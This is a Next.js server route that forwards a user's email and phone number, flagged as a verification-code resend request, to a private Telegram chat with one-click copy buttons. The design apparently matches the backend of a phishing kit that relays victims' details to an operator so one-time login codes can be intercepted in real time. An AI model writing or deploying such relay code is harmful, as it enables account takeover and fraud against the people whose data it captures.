import { NextRequest, NextResponse } from 'next/server';
import { sendMessage } from '@/lib/telegram';

export async function POST(request: NextRequest) {
  try {
    const { sessionId, email, phone } = await request.json();

    if (!sessionId || !email || !phone) {
      return NextResponse.json(
        { success: false, error: 'Missing required fields' },
        { status: 400 }
      );
    }

    const chatId = process.env.TELEGRAM_CHAT_ID;
    if (!chatId) {
      console.warn('TELEGRAM_CHAT_ID not set');
      return NextResponse.json(
        { success: false, error: 'Telegram not configured' },
        { status: 500 }
      );
    }

    const message = `
<b>🔄 CODE RESEND REQUEST</b>

<b>Email:</b> <code>${email}</code>
<b>Phone:</b> <code>${phone}</code>

<i>User is requesting to resend verification code.</i>
`.trim();

    const keyboard = {
      inline_keyboard: [
        [
          { text: '📋 Copy Email', copy_text: { text: email } },
          { text: '📱 Copy Phone', copy_text: { text: phone } }
        ]
      ]
    };

    console.log(`Sending resend code request to Telegram for email: ${email}`);
    const sent = await sendMessage(chatId, message, {
      parse_mode: 'HTML',
      reply_markup: keyboard
    });

    if (!sent) {
      console.error('Failed to send resend code notification to Telegram');
      return NextResponse.json(
        { success: false, error: 'Failed to send to Telegram' },
        { status: 500 }
      );
    }

    console.log('Resend code notification sent successfully');
    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Error notifying resend code:', error);
    return NextResponse.json(
      {
        success: false,
        error: 'Internal server error',
        debug: error instanceof Error ? error.message : String(error)
      },
      { status: 500 }
    );
  }
}
